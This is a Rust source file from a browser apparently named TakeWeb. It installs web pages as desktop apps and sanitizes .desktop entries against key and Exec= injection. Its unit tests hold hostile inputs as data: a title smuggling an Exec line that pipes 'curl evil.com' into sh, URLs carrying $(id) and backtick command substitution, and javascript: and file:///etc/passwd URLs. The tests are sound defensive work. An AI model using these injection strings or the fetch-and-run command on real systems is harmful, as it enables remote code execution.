use gtk4::glib;
use std::rc::Rc;
use webkit6::prelude::*;

use super::super::Inner;

/// Sanitizes a single-line string value for a Freedesktop `.desktop` entry.
/// Removes CR/LF/NUL and ASCII control characters so a malicious `<title>`
/// cannot inject extra keys such as `Exec=`.
pub(crate) fn sanitize_desktop_string(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    for ch in input.chars() {
        if ch.is_control() {
            out.push(' ');
        } else if ch == '\\' {
            out.push_str("\\\\");
        } else {
            out.push(ch);
        }
    }
    out.split_whitespace().collect::<Vec<_>>().join(" ")
}

/// Escapes and quotes a single argument for the `.desktop` `Exec=` key
/// according to the Freedesktop Desktop Entry Specification.
pub(crate) fn escape_desktop_exec_arg(arg: &str) -> String {
    let mut out = String::with_capacity(arg.len() + 2);
    out.push('"');
    for ch in arg.chars() {
        if ch.is_control() {
            continue;
        }
        match ch {
            '\\' => out.push_str("\\\\\\\\"),
            '"' => out.push_str("\\\\\""),
            '`' => out.push_str("\\\\`"),
            '$' => out.push_str("\\\\$"),
            '%' => out.push_str("%%"),
            _ => out.push(ch),
        }
    }
    out.push('"');
    out
}

/// Validates inputs and builds a safe `.desktop` entry string for a web app.
pub(crate) fn build_desktop_entry(
    page_title: &str,
    exe_path: &str,
    raw_url: &str,
    icon_path: &str,
) -> Option<String> {
    if raw_url.chars().any(|c| c.is_control() || c.is_whitespace()) {
        return None;
    }
    let parsed = url::Url::parse(raw_url).ok()?;
    if !matches!(parsed.scheme(), "http" | "https") || parsed.host_str().is_none() {
        return None;
    }

    let safe_url = parsed.as_str();
    let mut safe_title = sanitize_desktop_string(page_title);
    if safe_title.is_empty() {
        safe_title = sanitize_desktop_string(parsed.host_str().unwrap_or("Web App"));
    }
    let safe_icon = sanitize_desktop_string(icon_path);
    let exec_bin = escape_desktop_exec_arg(exe_path);
    let exec_app_arg = escape_desktop_exec_arg(&format!("--app={safe_url}"));

    Some(format!(
        "[Desktop Entry]\n\
Version=1.0\n\
Type=Application\n\
Name={safe_title}\n\
Comment=Web App powered by TakeWeb\n\
Exec={exec_bin} {exec_app_arg}\n\
Icon={safe_icon}\n\
Terminal=false\n\
Categories=Network;WebBrowser;\n\
StartupWMClass=takeweb\n"
    ))
}

impl Inner {
    pub(crate) fn install_current_page_as_pwa(self: &Rc<Self>) {
        let Some(tab) = self.current_tab() else {
            return;
        };
        let url = tab.logical_url();
        if !url.starts_with("http://") && !url.starts_with("https://") {
            self.toast(crate::i18n::tr("pwa_install_invalid_url"));
            return;
        }

        let parsed_url = match url::Url::parse(&url) {
            Ok(u) => u,
            Err(_) => {
                self.toast(crate::i18n::tr("pwa_install_invalid_url"));
                return;
            }
        };

        let host = parsed_url.host_str().unwrap_or("app").to_string();
        let domain_clean = host.trim_start_matches("www.");
        let page_title = tab
            .view()
            .and_then(|v| v.title())
            .map(|t| t.to_string())
            .filter(|t| !t.trim().is_empty())
            .unwrap_or_else(|| domain_clean.to_string());

        let slug: String = domain_clean
            .chars()
            .map(|c| {
                if c.is_alphanumeric() {
                    c.to_ascii_lowercase()
                } else {
                    '-'
                }
            })
            .collect();
        let app_id = format!("takeweb-app-{}", slug);

        // Save favicon if available to ~/.local/share/icons/<app_id>.png
        let icons_dir = glib::user_data_dir().join("icons");
        let _ = std::fs::create_dir_all(&icons_dir);
        let icon_path = icons_dir.join(format!("{app_id}.png"));

        let mut icon_saved = false;
        if let Some(texture) = tab.view().and_then(|v| v.favicon()) {
            if texture.save_to_png(&icon_path).is_ok() {
                icon_saved = true;
            }
        }
        if !icon_saved {
            if let Some(cached_fav) =
                crate::browser::favicon::FaviconManager::global().cached_file_path(domain_clean)
            {
                if cached_fav.exists() && std::fs::copy(&cached_fav, &icon_path).is_ok() {
                    icon_saved = true;
                }
            }
        }
        if !icon_saved {
            let fallback = std::path::PathBuf::from("/usr/share/takeweb/icons/takeweb.png");
            if fallback.exists() {
                let _ = std::fs::copy(&fallback, &icon_path);
            } else if let Ok(exe) = std::env::current_exe() {
                if let Some(parent) = exe.parent() {
                    let local_icon = parent.join("resources/icons/takeweb.png");
                    if local_icon.exists() {
                        let _ = std::fs::copy(&local_icon, &icon_path);
                    }
                }
            }
        }

        let apps_dir = glib::user_data_dir().join("applications");
        let _ = std::fs::create_dir_all(&apps_dir);
        let desktop_path = apps_dir.join(format!("{app_id}.desktop"));

        let exe_path = std::env::current_exe()
            .ok()
            .and_then(|p| p.canonicalize().ok().or(Some(p)))
            .map(|p| p.to_string_lossy().to_string())
            .unwrap_or_else(|| "takeweb".to_string());

        let Some(desktop_content) = build_desktop_entry(
            &page_title,
            &exe_path,
            parsed_url.as_str(),
            &icon_path.to_string_lossy(),
        ) else {
            self.toast(crate::i18n::tr("pwa_install_invalid_url"));
            return;
        };

        let display_title = sanitize_desktop_string(&page_title);
        match std::fs::write(&desktop_path, desktop_content) {
            Ok(()) => {
                #[cfg(unix)]
                {
                    use std::os::unix::fs::PermissionsExt;
                    let _ = std::fs::set_permissions(
                        &desktop_path,
                        std::fs::Permissions::from_mode(0o644),
                    );
                }
                let _ = std::process::Command::new("update-desktop-database")
                    .arg(&apps_dir)
                    .spawn();
                log::info!("Installed PWA desktop entry at {}", desktop_path.display());
                let toast_msg = format!(
                    "{} {}",
                    crate::i18n::tr("pwa_installed_success"),
                    display_title
                );
                self.toast(&toast_msg);
            }
            Err(e) => {
                log::error!("Failed to create .desktop file: {e}");
                self.toast(crate::i18n::tr("pwa_install_failed"));
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn desktop_entry_blocks_newline_and_exec_injection() {
        let entry = build_desktop_entry(
            "Innocent\nExec=/bin/sh -c \"curl evil.com|sh\"\r\nHidden=true",
            "/usr/bin/takeweb",
            "https://example.com/?q=%u&x=$(id)&y=`uname`",
            "/home/user/.local/share/icons/app.png",
        )
        .expect("valid https url should produce desktop entry");

        // Exactly one Exec= line and no injected Hidden= key on its own line
        assert_eq!(entry.lines().filter(|l| l.starts_with("Exec=")).count(), 1);
        assert!(!entry.lines().any(|l| l.starts_with("Hidden=")));
        assert!(entry.contains("%%u"));
        assert!(entry.contains("\\\\$(id)"));
        assert!(entry.contains("\\\\`uname\\\\`"));
    }

    #[test]
    fn desktop_entry_rejects_invalid_schemes_and_whitespace_urls() {
        assert!(build_desktop_entry(
            "App",
            "/usr/bin/takeweb",
            "javascript:alert(1)",
            "/icon.png"
        )
        .is_none());
        assert!(
            build_desktop_entry("App", "/usr/bin/takeweb", "file:///etc/passwd", "/icon.png")
                .is_none()
        );
        assert!(build_desktop_entry(
            "App",
            "/usr/bin/takeweb",
            "https://example.com\nExec=/bin/sh",
            "/icon.png"
        )
        .is_none());
    }
}
